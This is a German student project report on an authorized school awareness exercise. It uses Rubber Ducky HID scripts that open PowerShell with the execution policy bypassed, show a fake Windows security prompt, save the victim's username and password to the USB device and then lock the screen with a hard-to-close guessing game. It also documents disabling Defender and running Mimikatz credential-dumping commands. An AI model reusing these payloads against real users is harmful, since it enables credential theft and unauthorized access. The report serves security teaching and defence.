Gruppen Mitglieder: Petra Bernroitner, Lisa Hintermaier, Sarah Krottenhammer          
Fach: ITSE5- Übungen        
Datum: 09.11.2026, 16.11.2026, 26.11.2026, 27.11.2026, 30.11.2026         

---

# Bericht PhishnGame

## Darstellung der Idee (Angriffsart, Zielgruppe, Bezug zu realen Angriffen)

### Unsere ursprüngliche Idee:
Bei der Benuteranmeldung am Schul-PC wird mittels RubberDucky der Benutzer und das Passwort abgefangen. Dann melden wir uns als Angreifer bei dem abgefangenen Benutzer an und spielen per Powershell ein Spiel ein, dass bei der nächsten Anmeldung des Victims für einige Minuten ausgeführt wird. Dieser kann das Spiel dann erst nach dem Gewinn wieder verlassen.           
Aufgrund gewisser Probleme (genauer beschrieben in der Umsetzung) mussten wir unsere Idee ändern.
### Endgültige Idee:
Da wir bei der Anmeldung die Benutzerdaten nicht abfragen können aufgrund von Secure Sign-In, fragen wir diese erst nach der Anmeldung ab. Dazu wird ein Credentials-Fenster geöffnet, wo im Angriffsfall der User seine Anmeldedaten eingibt. Diese werden dann in einem Textfile auf dem RubberDucky gespeichert. Bestätigt das Victim die Eingabe im Credentials-Fenster, wird vom RubberDucky ein Zahlenrate-Spiel ausgeführt, welches das Victim bis zum Erraten einer Zufallszahl nicht mehr verlassen kann. Der RubberDucky wird dabei in einen USB-Port des Schul-PCs gesteckt.      
Gleichzeitig können 2 Schüler:innen angegriffen werden, da 2 RubberDuckys zur Verfügung stehen.         

### Angriffsart:           
Es handelt sich um einen Social -Engineering-Angriff in Kombination mit einem HID-basierten Angriff (HID = Human Interface Device).
Es handelt sich um Social Engineering, da die Opfer durch ein Credentials-Fenster dazu verleitet werden, ihre persönlichen Anmeldedaten freiwillig einzugeben. Dabei wird das Vertrauen der Benutzer ausgenutzt, um an vertrauliche Informationen zu gelangen.
Außerdem handelt sich um einen HID-basierten Angriff, da der Rubber Ducky vom Computer als gewöhnliche USB-Tastatur erkannt wird. Dadurch kann er automatisiert Tastatureingaben ausführen und Befehle auf dem Schul-PC auslösen.          
                  
### Zielgruppe:           
Schüler:innen der 4AHITS            

### Bezug zu realen Angriffen          
Unsere Idee ähnelt mehreren realen Angriffsmethoden:         
1) Manipulierte USB-Geräte, die sich als Tastatur ausgeben und dadurch Befehle auf einem fremden Computer ausführen.    
2) Credential Phishing: Durch gefälschte Anmeldefenster werden Benutzer dazu verleitet, ihre Zugangsdaten preiszugeben.    
3) Ransomware / Screen Locker: Das Zahlenrate-Spiel ähnelt Screen-Locker-Angriffen, bei welchen der Zugriff auf den Computer durch eine Bildschirmsperre eingeschränkt wird. Im Gegensatz zu klassischer Ransomware wird bei unserer Idee kein Lösegeld gefordert.       

### Real ausgeführter, ähnlicher Angriff:
FIN7 – BadUSB-Angriff
Die Cyberkriminelle Gruppe FIN7 verschickte USB-Sticks an Unternehmen in den USA. Die Sendungen enthielten gefälschte Geschenkkarten und sollten die Empfänger dazu verleiten, die USB-Sticks an ihre Computer anzuschließen.
Nach dem Anschließen erkannte der Computer das Gerät als Tastatur. Der USB-Stick führte daraufhin automatisch Tastatureingaben aus, um Schadsoftware auf dem Computer auszuführen.       

---

## Ethischer Rahmen (Freigabe, eigene Regeln, Aufklärung der Betroffenen)

### Freigabe             
Die Erlaubnis haben wir von unseren Labor-Lehrern Herr Matejka und Herr Probst. Diese Freigabe reicht über das ganze Schulnetz, man muss aber bei den externen Seiten bzw. Diensten darauf achten, dass man keine Probleme mit Microsoft bekommt. Die Testumgebung begrenzt sich auf das Labor und darf nicht außerhalb des Schulnetzes sein.         
 
### Eigene Regeln          
Wir verwenden den Rubber Ducky um Benutzerdaten sowie das Passwort zu lesen. Dabei wird das Passwort von uns gelesen, aber nicht weitergegeben. Dieser Angriff umfasst nur das Ausführen des Power Shell Codes, das gefälschte HTL-Anmelde Fenster und das Spiel. Darüber hinaus sind keine Hintertüren oder dauerhaften Änderungen geplant bzw. programmiert worden.            
 
### Aufklärung der Betroffenen           
Am Ende des Spiels wird aufgeklärt, dass das ein Test war. Zusätzlich müssen sie herausfinden, wie man das Programm beenden kann. Im Notfall sollen die Schüler den Lehrer um diese Information Fragen. (TaskManager Prozess Kicken)         
Das Ziel ist es zu sensibilisieren, dass auch in einer gewohnten bzw. "geschützten" Umgebung, jederzeit ein Angriff geschehen kann. Vorbildlich ist es, wenn man immer seinen Rechner und Arbeitsplatz auf USB-Sticks prüft.        

---

## Umsetzung:

### Umsetzung: Anmeldedaten abfragen - Sarah

```text
REM HTL Braunau - Anmeldedaten abfragen und speichern
ATTACKMODE HID STORAGE

REM Wartezeit (z. B. damit man sich vorher anmelden kann)
DELAY 60000
DELAY 60000
DELAY 60000

GUI r
DELAY 800
STRING powershell -NoP -ep Bypass
ENTER
DELAY 2500

REM Fenster maximieren, Titel ändern und versuchen TopMost zu setzen
STRING try{$host.UI.RawUI.WindowTitle='Systemupdate - Bitte warten, Fenster nicht schliessen'; Add-Type -Name W -Namespace N -MemberDefinition '[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int c);[DllImport("user32.dll")]public static extern bool SetWindowPos(IntPtr h,IntPtr i,int x,int y,int cx,int cy,uint f);'; $h=(Get-Process -Id $PID).MainWindowHandle; [N.W]::ShowWindow($h,3); [N.W]::SetWindowPos($h,-1,0,0,0,0,3)}catch{}
ENTER
DELAY 800

REM === Security-Meldung anzeigen ===
STRING Clear-Host; Write-Host ""; Write-Host " ==============================================================" -ForegroundColor Cyan; Write-Host "      WINDOWS SICHERHEIT - SICHERHEITSPRUEFUNG ERFORDERLICH" -ForegroundColor Yellow; Write-Host " ==============================================================" -ForegroundColor Cyan; Write-Host ""; Write-Host "  Sehr geehrte/r Benutzer/in," -ForegroundColor White; Write-Host ""; Write-Host "  aus Sicherheitsgruenden ist eine erneute Bestaetigung Ihrer" -ForegroundColor White; Write-Host "  HTLBRAUNAU-Anmeldedaten erforderlich." -ForegroundColor White; Write-Host ""; Write-Host "  Diese Pruefung wurde automatisch durch die IT-Sicherheitsrichtlinien" -ForegroundColor Gray; Write-Host "  Ihrer Organisation ausgeloest, um unbefugten Zugriff zu verhindern" -ForegroundColor Gray; Write-Host "  und die Integritaet des Systems sicherzustellen." -ForegroundColor Gray; Write-Host ""; Write-Host "  Bitte geben Sie im naechsten Schritt Ihren Benutzernamen und" -ForegroundColor White; Write-Host "  Ihr Kennwort ein, um den Vorgang abzuschliessen." -ForegroundColor White; Write-Host ""; Write-Host "  Druecken Sie die Eingabetaste, um fortzufahren..." -ForegroundColor Green
ENTER
DELAY 500

REM === Credentials abfragen und auf dem Ducky speichern ===
STRING $null = Read-Host; Clear-Host; $d=(Get-Volume -FileSystemLabel DUCKY -EA 0).DriveLetter; if(!$d){$d=(Get-Volume|?{$_.DriveType -eq 'Removable'}|select -First 1).DriveLetter}; $c=Get-Credential -Message 'HTLBRAUNAU Anmeldung'; if($c){"Username: $($c.UserName)`nPassword: $($c.GetNetworkCredential().Password)`nZeit: $(Get-Date)" | Out-File "$d`:\HTL_Creds.txt" -Encoding utf8}
ENTER

REM ============================================================
REM Hier würde das Spiel starten
REM (z. B. das vorbereitete Zahlenratespiel aufrufen)
REM ============================================================
```

### Erklärung

Nach dem Einstecken des USB Rubber Duckys wird eine gefälschte Sicherheitsmeldung angezeigt, die Anmeldedaten des Benutzers abgefragt und diese auf dem USB-Stick gespeichert. `REM` ist der Beginn einer Kommentarzeile.

```text
ATTACKMODE HID STORAGE
```

Durch diesen Befehl wird der Rubber Ducky gleichzeitig als Tastatur und als USB-Speichergerät erkannt. Dadurch kann er Tastatureingaben senden und gleichzeitig Dateien auf dem Stick speichern.

```text
DELAY 60000
...
```

Mit `DELAY` werden mehrere Verzögerungen eingebaut. Dadurch hat der Benutzer Zeit, sich am Computer anzumelden, bevor das eigentliche Skript startet.

```text
GUI r
STRING powershell -NoP -ep Bypass
ENTER
```

Mit der Tastenkombination Windows + R wird das Ausführen-Fenster geöffnet. Anschließend wird PowerShell gestartet. (`-NoP` = kein Profil laden und `-ep Bypass` = Execution Policy wird umgangen)

```text
try{
  $host.UI.RawUI.WindowTitle='Systemupdate - Bitte warten, Fenster nicht schliessen'
  ...
  ShowWindow(..., 3)
  SetWindowPos(..., -1)
}catch{}
```

Direkt nach dem Start wird das PowerShell-Fenster maximiert, der Fenstertitel geändert und versucht, das Fenster im Vordergrund zu halten.

             
### Code von Spiel - Lisa: 
  
``` ssh 
REM 5 Minuten warten (5 * 60 * 1000 = 300000 ms)
DELAY 300000

GUI r
DELAY 800
STRING powershell -NoExit -WindowStyle Maximized
ENTER
DELAY 1500

STRING $code = @'
ENTER
STRING $timeoutSeconds = 300
ENTER
STRING $startTime = Get-Date
ENTER
STRING $secret = Get-Random -Minimum 1 -Maximum 101
ENTER
STRING $versuche = 0
ENTER
STRING $gewonnen = $false
ENTER
STRING Clear-Host
ENTER
STRING Write-Host "=== Zahlenraten (1-100) ===" -ForegroundColor Cyan
ENTER
STRING Write-Host "Du hast maximal 5 Minuten. Viel Erfolg!" -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING while (((Get-Date) - $startTime).TotalSeconds -lt $timeoutSeconds) {
ENTER
STRING     $rest = [math]::Round($timeoutSeconds - ((Get-Date) - $startTime).TotalSeconds)
ENTER
STRING     Write-Host "Verbleibende Zeit: $rest Sekunden" -ForegroundColor DarkGray
ENTER
STRING     $eingabe = Read-Host "Dein Tipp"
ENTER
STRING     if ([string]::IsNullOrWhiteSpace($eingabe)) { continue }
ENTER
STRING     if ($eingabe -match '^\d+$') {
ENTER
STRING         $zahl = [int]$eingabe
ENTER
STRING         $versuche++
ENTER
STRING         if ($zahl -eq $secret) {
ENTER
STRING             Write-Host ""
ENTER
STRING             Write-Host "Richtig! Die Zahl war $secret." -ForegroundColor Green
ENTER
STRING             Write-Host "Du hast $versuche Versuch(e) gebraucht." -ForegroundColor Green
ENTER
STRING             $gewonnen = $true
ENTER
STRING             break
ENTER
STRING         }
ENTER
STRING         elseif ($zahl -lt $secret) { Write-Host "Zu niedrig!" -ForegroundColor Yellow }
ENTER
STRING         else { Write-Host "Zu hoch!" -ForegroundColor Yellow }
ENTER
STRING     }
ENTER
STRING     else { Write-Host "Bitte nur eine Zahl eingeben." -ForegroundColor Red }
ENTER
STRING }
ENTER
STRING Clear-Host
ENTER
STRING if ($gewonnen) {
ENTER
STRING     Write-Host "Spiel beendet - du hast gewonnen!" -ForegroundColor Green
ENTER
STRING } else {
ENTER
STRING     Write-Host "Zeit abgelaufen! Die gesuchte Zahl war $secret." -ForegroundColor Red
ENTER
STRING }
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host "  AUFKLAERUNG / WICHTIGER HINWEIS" -ForegroundColor Red
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Dieses Spiel wurde ueber einen USB-Stick gestartet." -ForegroundColor Yellow
ENTER
STRING Write-Host "Schaut IMMER nach, welche USB-Sticks am PC stecken!" -ForegroundColor Yellow
ENTER
STRING Write-Host "Unbekannte USB-Sticke koennen gefaehrlich sein." -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Druecke eine Taste zum Beenden..."
ENTER
STRING $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
ENTER
STRING '@
ENTER
DELAY 500
STRING $code | Out-File -FilePath "$env:TEMP\spiel.ps1" -Encoding utf8
ENTER
DELAY 700
STRING powershell -ExecutionPolicy Bypass -WindowStyle Maximized -File "$env:TEMP\spiel.ps1"
ENTER
```

### Anmerkung zum Spiel: Die aktuelle Version von dem Spiel ist im Code unterhalb, der Code hier dient nur zum Verständnis. Es wurden Änderungen vorgenommen

### Erklärung zu dem Spiel: 
Es ist ein einfaches Zahlenraten-Spiel in der PowerShell:

Der Computer denkt sich eine geheime Zahl zwischen 1 und 100 aus.
Der Spieler hat 5 Minuten Zeit, die Zahl zu erraten.
Bei jedem Tipp bekommt man die Rückmeldung „Zu niedrig!“ oder „Zu hoch!“.
Wenn die richtige Zahl erraten wird → Gewinn-Meldung.
Wenn die Zeit abläuft → die gesuchte Zahl wird angezeigt.

Danach erscheint die Aufklärungs-Meldung:             
Dieses Spiel wurde über einen Rubber Ducky gestartet.       
Das Spiel schließt sich bewusst nicht automatisch, nachdem die Zahl erraten wurde oder die Zeit abgelaufen ist. Stattdessen bleibt das maximierte Fenster offen und lässt sich nicht einfach „wegklicken“. Damit bauen wir eine zweite Challenge ein: Die Schüler müssen selbst erkennen, dass im Hintergrund ein Prozess läuft, und diesen gezielt über den Task-Manager beenden.

Zum Schluss habe ich noch einen Timer eingebaut, damit man den Rubber Ducky einstecken kann, bevor der Schüler: inn den Raum betritt, damit die Schüler nichts davon mitbekommen. 



KI Aufwand: Zuerst haben wir Ideen gesammelt, welche Spiele man einbauen kann und welche Spiele auch lustig für die Schüler sind. Dannach habe ich versucht ein Grundkonzept für das Spiel aufzubauen. Die Grund Ansätze des Spieles haben funktioniert, jedoch habe ich es in C geschrieben und  habe dann mit der KI (Crock) darüber gearbeitet, dass man es auf den Rubber Ducky spielen kann und dann auch auf der PowerShell ausführen kann. 

---

### Fertiger Code: Anmeldung + Spiel: 

``` ssh
REM HTL Braunau - Credentials + Spiel
ATTACKMODE HID STORAGE
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
DELAY 60000
 
GUI r
DELAY 800
STRING powershell -NoP -ep Bypass
ENTER
DELAY 2500
 
STRING try{$host.UI.RawUI.WindowTitle='Systemupdate - Bitte warten, Fenster nicht schliessen'; Add-Type -Name W -Namespace N -MemberDefinition '[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int c);[DllImport("user32.dll")]public static extern bool SetWindowPos(IntPtr h,IntPtr i,int x,int y,int cx,int cy,uint f);'; $h=(Get-Process -Id $PID).MainWindowHandle; [N.W]::ShowWindow($h,3); [N.W]::SetWindowPos($h,-1,0,0,0,0,3)}catch{}
ENTER
DELAY 800
 
STRING $code = @'
ENTER
STRING $timeoutSeconds = 300
ENTER
STRING $startTime = Get-Date
ENTER
STRING $secret = Get-Random -Minimum 1 -Maximum 101
ENTER
STRING $versuche = 0
ENTER
STRING $gewonnen = $false
ENTER
STRING try { $host.UI.RawUI.WindowTitle = "Wichtiges Systemupdate" } catch {}
ENTER
STRING Clear-Host
ENTER
STRING Write-Host "=== Zahlenraten (1-100) ===" -ForegroundColor Cyan
ENTER
STRING Write-Host "Du hast maximal 5 Minuten. Viel Erfolg!" -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING while (((Get-Date) - $startTime).TotalSeconds -lt $timeoutSeconds) {
ENTER
STRING     $rest = [math]::Round($timeoutSeconds - ((Get-Date) - $startTime).TotalSeconds)
ENTER
STRING     Write-Host "Verbleibende Zeit: $rest Sekunden" -ForegroundColor DarkGray
ENTER
STRING     $eingabe = Read-Host "Dein Tipp"
ENTER
STRING     if ([string]::IsNullOrWhiteSpace($eingabe)) { continue }
ENTER
STRING     if ($eingabe -match '^\d+$') {
ENTER
STRING         $zahl = [int]$eingabe
ENTER
STRING         $versuche++
ENTER
STRING         if ($zahl -eq $secret) {
ENTER
STRING             Write-Host ""
ENTER
STRING             Write-Host "Richtig! Die Zahl war $secret." -ForegroundColor Green
ENTER
STRING             Write-Host "Du hast $versuche Versuch(e) gebraucht." -ForegroundColor Green
ENTER
STRING             $gewonnen = $true
ENTER
STRING             break
ENTER
STRING         }
ENTER
STRING         elseif ($zahl -lt $secret) { Write-Host "Zu niedrig!" -ForegroundColor Yellow }
ENTER
STRING         else { Write-Host "Zu hoch!" -ForegroundColor Yellow }
ENTER
STRING     }
ENTER
STRING     else { Write-Host "Bitte nur eine Zahl eingeben." -ForegroundColor Red }
ENTER
STRING }
ENTER
STRING Clear-Host
ENTER
STRING if ($gewonnen) {
ENTER
STRING     Write-Host "Spiel beendet - du hast gewonnen!" -ForegroundColor Green
ENTER
STRING } else {
ENTER
STRING     Write-Host "Zeit abgelaufen! Die gesuchte Zahl war $secret." -ForegroundColor Red
ENTER
STRING }
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host "  AUFKLAERUNG / WICHTIGER HINWEIS" -ForegroundColor Red
ENTER
STRING Write-Host "========================================" -ForegroundColor Red
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Dieses Spiel wurde ueber einen USB-Stick gestartet." -ForegroundColor Yellow
ENTER
STRING Write-Host "Schaut IMMER nach, welche USB-Sticks am PC stecken!" -ForegroundColor Yellow
ENTER
STRING Write-Host "Unbekannte USB-Sticke koennen gefaehrlich sein." -ForegroundColor Yellow
ENTER
STRING Write-Host ""
ENTER
STRING Write-Host "Finde heraus, wie du das Programm immer beenden kannst. Im Notfall frage deinen Lehrer um einen Tipp."
ENTER
STRING $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
ENTER
STRING '@
ENTER
DELAY 400
STRING $code | Out-File -FilePath "$env:TEMP\spiel.ps1" -Encoding utf8
ENTER
DELAY 600
 
STRING Clear-Host; Write-Host ""; Write-Host "  ==============================================================" -ForegroundColor Cyan; Write-Host "       WINDOWS SICHERHEIT - SICHERHEITSPRUEFUNG ERFORDERLICH" -ForegroundColor Yellow; Write-Host "  ==============================================================" -ForegroundColor Cyan; Write-Host ""; Write-Host "  Sehr geehrte/r Benutzer/in," -ForegroundColor White; Write-Host ""; Write-Host "  aus Sicherheitsgruenden ist eine erneute Bestaetigung Ihrer" -ForegroundColor White; Write-Host "  HTLBRAUNAU-Anmeldedaten erforderlich." -ForegroundColor White; Write-Host ""; Write-Host "  Diese Pruefung wurde automatisch durch die IT-Sicherheitsrichtlinien" -ForegroundColor Gray; Write-Host "  Ihrer Organisation ausgeloest, um unbefugten Zugriff zu verhindern" -ForegroundColor Gray; Write-Host "  und die Integritaet des Systems sicherzustellen." -ForegroundColor Gray; Write-Host ""; Write-Host "  Bitte geben Sie im naechsten Schritt Ihren Benutzernamen und" -ForegroundColor White; Write-Host "  Ihr Kennwort ein, um den Vorgang abzuschliessen." -ForegroundColor White; Write-Host ""; Write-Host "  Druecken Sie die Eingabetaste, um fortzufahren..." -ForegroundColor Green
ENTER
DELAY 500
 
STRING $null = Read-Host; Clear-Host; $d=(Get-Volume -FileSystemLabel DUCKY -EA 0).DriveLetter; if(!$d){$d=(Get-Volume|?{$_.DriveType -eq 'Removable'}|select -First 1).DriveLetter}; $c=Get-Credential -Message 'HTLBRAUNAU Anmeldung'; if($c){"Username: $($c.UserName)`nPassword: $($c.GetNetworkCredential().Password)`nZeit: $(Get-Date)" | Out-File "$d`:\HTL_Creds.txt" -Encoding utf8}; powershell -ExecutionPolicy Bypass -WindowStyle Maximized -File "$env:TEMP\spiel.ps1"
ENTER

```    

### Fotos zur Darstellung des Angriffes:      
![](https://github.com/user-attachments/assets/da097547-e471-4806-a2b0-4e411c1cfcb9)     
![](https://github.com/user-attachments/assets/3556df46-af07-43bd-96c9-f5980382e61e)         
![](https://github.com/user-attachments/assets/5d454baa-2b30-4c4e-85cd-b9aa41295ef9)        
![](https://github.com/user-attachments/assets/1a849ffc-07bc-4a9c-a321-c8cf44ed57ef)         



### Mimikatz im Proof-of-Concept zu Windows-Anmeldedaten - Petra 

### Was ist Mimikatz?
Mimikatz ist ein Open-Source-Tool mit dem man eine Windows Sicherheitslücke zeigen kann: Windows speichert Anmeldeinformationen (Passwörter, Hashes, Kerberos-Tickets) teilweise im Klartext im Arbeitsspeicher des Prozesses lsass.exe (Local Security Authority Subsystem Service). Mimikatz liest diesen Speicher aus und macht die dort liegenden Daten sichtbar.
 
Mimikatz ist heutzutage ein Standardwerkzeug in Penetrationstests, wird aber auch von Angreifern missbraucht. 
Es ist kein Virus, es verbreitet sich nicht selbst, installiert keine Hintertüren und greift nicht auf das Netzwerk zu. 
Es liest nur den lokalen Speicher des Rechners aus, auf dem es ausgeführt wird.

**Kernfunktion für unseren PoC:**
 
```privilege::debug``` – verschafft dem Tool Debug-Rechte (Voraussetzung für den Speicherzugriff).
```sekurlsa::logonpasswords``` – liest Anmeldedaten (Benutzername, Domäne, NTLM-Hash, teils Klartextpasswort) aus dem LSASS-Speicher.
 
### Versuch
 
Ursprünglich war der Plan, Mimikatz auf einem Rubber Ducky auszuführen, nachdem man sich auf dem Rechner angemeldet hat.
 
1. Mimikatz von der offiziellen GitHub-Seite heruntergeladen und entpacken.     (https://github.com/gentilkiwi/mimikatz/releases)      
![](https://github.com/user-attachments/assets/89b5aa22-8e5f-4275-aeb5-5ba2e71a44af)        

2. Windows Defender erkannte das Tool sofort als „HackTool" und blockierte Download.
3. Windows Defender und den Browser SmartScreen ausschalten
4. zusätzlich Ordnerausschluss in den Defender-Einstellungen (da darf was "bösartiges" liegen)
5. Ausführung von Mimikatz.exe als Administrator auf dem Schulrechner (da konnte man sich Admin Rechte geben) 
### Testbefehle:     
```privilege::debug``` -> erfolgreich (Antwort = Privilege '20' OK).         

![](https://github.com/user-attachments/assets/1882a785-0155-44e7-bd56-9d7ad3c2dd41)       

``sekurlsa::logonpasswords``` -> schlug fehl (Antwort =  ERROR kuhl_m_sekurlsa_acquireLSA)  

![](https://github.com/user-attachments/assets/d9b1f980-c421-4839-b456-7f5774bca897)        


- Der Fehler *acquireLSA* bedeutet, dass Windows den Zugriff auf den LSASS-Speicher verweigert. 
- Ursache: LSA-Schutz (RunAsPPL) -> ab Windows 11 bei Neuinstallationen standardmäßig aktiv 
- kennzeichnet *lsass.exe* als geschützten Prozess, sogar mit Administratorrechte kann man den Speicher nicht auslesen
- es kann Credential Guard aktiv sein ->  Anmeldeinformationen werden in einer virtualisierten Umgebung isoliert und Auslesen von Klartextpasswörter vollständig verhindert

 
 
```lsadump::sam``` -> teilweise (Antwort = Domain und Syskey + Zugriff verweigert)
 
Es versucht lokale Benutzer-Hashes direkt aus der SAM-Datenbank der Festplatte zu lesen      
![](https://github.com/user-attachments/assets/2db09093-cf7f-4dde-a052-6a1be5ce9617)      


Syskey wird verwendet, um den Boot Key der SAM-Datenbank und andere Systemgeheimnisse zu schützen. 
*SAM = Security Account Manager (Sicherheitskonten-Manager)* -> lokale Benutzerkontodatenbank von Windows

 
**SAM entschlüsseln?**
 
Um lokale Benutzer-Hashes aus der SAM zu entschlüsseln, benötigt man:
 
- Die SAM-Registrierungsdatei (die verschlüsselten Hashes)
- Den Boot Key
Wenn man wie hier nur den "Syskey" hat, aber keine SYSTEM-Registrierungsdatei oder keinen extrahierten Boot Key, kann man (leider) die SAM nicht enschlüsseln.
 
Ein Wechsel auf ältere Mimikatz-Versionen (2.1.1, 2.2.1) brachte keine Änderung.
 
### Endergebnis
*Der Angriff ist an den Sicherheitsmechanismen von Windows 11 gescheitert.*
Dieser Versuch zeigt nicht, dass Mimikatz nicht funktioniert, sondern dass die Sicherheitsmechanismen von Windows 11 stärker sind und es gute Gegenmaßnahmen gegen *Credential Dumping* (Anmeldeinformationsdiebstahl) gibt. Die mehrschichtigen Schutzmechanismen (LSA Protection, Credential Guard, Defender-Signaturen) haben den Versuch abgewehrt bzw. blockiert.
 
*Die KI Deepseek hat bei allgemeinen Fragen geholfen wie z.B. "Was macht Mimikatz" und bei der Suche von bestimmten Befehlen. 
Anhand der Information wurden die Texte selbst geschrieben.*

---

## Durchführung:

Die zwei Rubber Duckys die wir präperiert haben stecken wir in der Stunde bevor die 4 AHITS kommt in zwei ausgewählte PCs. Bis der Timer abgelaufen ist können die Schüler und Schülerinnen ganz normal am PC arbeiten, und merken gar nichts davon. Wenn dann die 20 Minuten abgelaufen sind, öffnet sich das Ausführen-Fenster (Win+R) und die PowerShell wird geöffnet und der Code wird automatisch eingespielt. Während der Code eingespielt wird kann nichts mehr anklicken. Dannach erscheint das Eingabe Feld für die Benutzerdaten. Nachdem der Schüler dann Benutzername und Passwort eingegeben hat wird das Spiel gestartet, auch dieses Spiel kann man nicht mehr wegklicken, man muss es per Taskmanager stoppen. Die Benutzerdaten können wir dann über den Rubber Ducky einsehen. 

---

## Zusammenfassung der Ergebnisse: 

Unser Projekt bestand aus zwei Teilen mit gegensätzlichem Ergebnis. Der Social-Engineering- und HID-Angriff hat funktioniert: Der Rubber Ducky wird vom Schul-PC als Tastatur erkannt, öffnet automatisch die PowerShell und zeigt eine gefälschte Windows-Sicherheitsmeldung an. Gibt das Opfer daraufhin seine Anmeldedaten ein, werden Benutzername, Passwort und Uhrzeit in einer Textdatei auf dem Ducky gespeichert. Anschließend startet das Zahlenrate-Spiel, das sich nicht einfach schließen lässt und nur über den Task-Manager beendet werden kann. Durch zwei vorbereitete Rubber Duckys konnten
zwei Schüler:innen gleichzeitig angegriffen werden. Da die Anmeldedaten nicht technisch "geknackt", sondern vom Opfer freiwillig eingegeben wurden – der Angriff funktioniert also über das Vertrauen der Benutzer, nicht über eine Sicherheitslücke.

Der zweite Teil, das Auslesen der gespeicherten Windows-Anmeldedaten mit Mimikatz, ist dagegen gescheitert. Zwar ließ sich der Defender umgehen und der Debug-Befehl (privilege::debug) ausführen, das eigentliche Auslesen der Passwörter aus dem LSASS-Speicher (sekurlsa::logonpasswords) wurde aber durch die Schutzmechanismen von Windows 11 – LSA Protection (RunAsPPL) und vermutlich Credential Guard – blockiert. Auch der Umweg über die SAM-Datenbank und ältere Mimikatz-Versionen brachte keinen Erfolg.

Insgesamt zeigt das Projekt: Technische Schutzmechanismen wie Secure Sign-In, LSA Protection und Credential Guard sind sehr wirksam und haben unsere Angriffe mehrfach gestoppt. Die größte Schwachstelle bleibt der Mensch – genau hier setzt unser Awareness-Ziel an. Wer unbekannte USB-Sticks prüft und bei unerwarteten Anmeldefenstern misstrauisch wird, kann genau diesen Angriff verhindern.

Auswertungen aus den Angriffen: Unser Angriff hat leider nicht funktioniert, da die Schüler und Schülerinnen bevor der Rubber Ducky ausgelöst hat den Angriff schon erkannt haben und somit gleich gegengewirkt haben. Dies zeigt wiederrum das die Schüler und Schülerinnen schon sehr gut geschult sind. 

---


## Gegenmaßnahmen: Woran erkennt man den Angriff, wie schützt man sich? 

1) Unbekannter USB-Stick am PC –  Vor dem Anmelden kurz prüfen, was in den USB-Ports steckt. Zudem keine fremden USB-Sticks einstecken, die davor nicht geprüft werden. 
2) Tastatur „tippt von selbst“ – beim unserem Angriff öffnet sich plötzlich das Ausführen-Fenster (Win+R), PowerShell startet, Text erscheint ohne das man etwas tun muss.       
3) Unerwartetes Anmelde-/Credentials-Fenster – ein echtes Windows fragt nach der Anmeldung  nicht nochmal nach Benutzername und Passwort. So ein Fenster mitten in der Sitzung ist verdächtig. Zudem lässt sich das Fenster nicht einfach schließen, das deutet auf bösartigen code hin.           

---


## Reflexion: Was würdet ihr anders machen?
Das Projekt hat uns gezeigt, wie stark moderne Sicherheitsmechanismen sind – und das war gleichzeitig unsere größte Hürde. Unsere ursprüngliche Idee, die Anmeldedaten direkt beim Login abzufangen, ließ sich wegen Secure Sign-In nicht umsetzen. Beim nächsten Mal würden wir die Sicherheitskonfiguration der Ziel-PCs früher testen, bevor wir ein Konzept festlegen. So hätten wir uns die Planungsarbeit an einer Idee gespart, die technisch von Anfang an nicht funktionieren konnte, und von Beginn an auf die umgesetzte Variante mit dem Credentials-Fenster gesetzt.               
 
Ähnlich war es beim Mimikatz-Versuch: Der Angriff ist an LSA Protection, Credential Guard und dem Windows Defender gescheitert. Das war kein Fehler von uns, sondern ein Zeichen dafür, dass Windows 11 gut abgesichert ist. Trotzdem würden wir im Nachhinein schon vorab prüfen, ob RunAsPPL und Credential Guard aktiv sind, um den Aufwand  einschätzen zu können. Interessant wäre gewesen, den Versuch zusätzlich auf einem älteren oder bewusst unsicher konfigurierten Testsystem durchzuführen, um den Unterschied zwischen geschützten und ungeschützten Rechnern direkt zu zeigen.               

Beim Spiel selbst hat uns vor allem die Entwicklung Zeit gekostet, weil wir es zuerst in C aufgebaut und erst später auf PowerShell bzw. den Rubber Ducky umgestellt haben. Hätten wir von Anfang an in PowerShell gearbeitet, wäre der Weg kürzer gewesen.                

---

### Aufgabenverteilung:
Petra Bernroitner: Mimikatz         
Lisa Hintermaier: Entwicklung des Spiel + Anpassungen mit Sarah, damit das Spiel mit dem Abfangen der Daten zusammenhängt    
Sarah Krottenhammer: Umsetzung der Anmeldedaten abfragen + Zusammenhang mit dem Spiel aufbauen mit Lisa
Der Bericht und die allgemeine Recherche wurde von uns allen gemacht. 
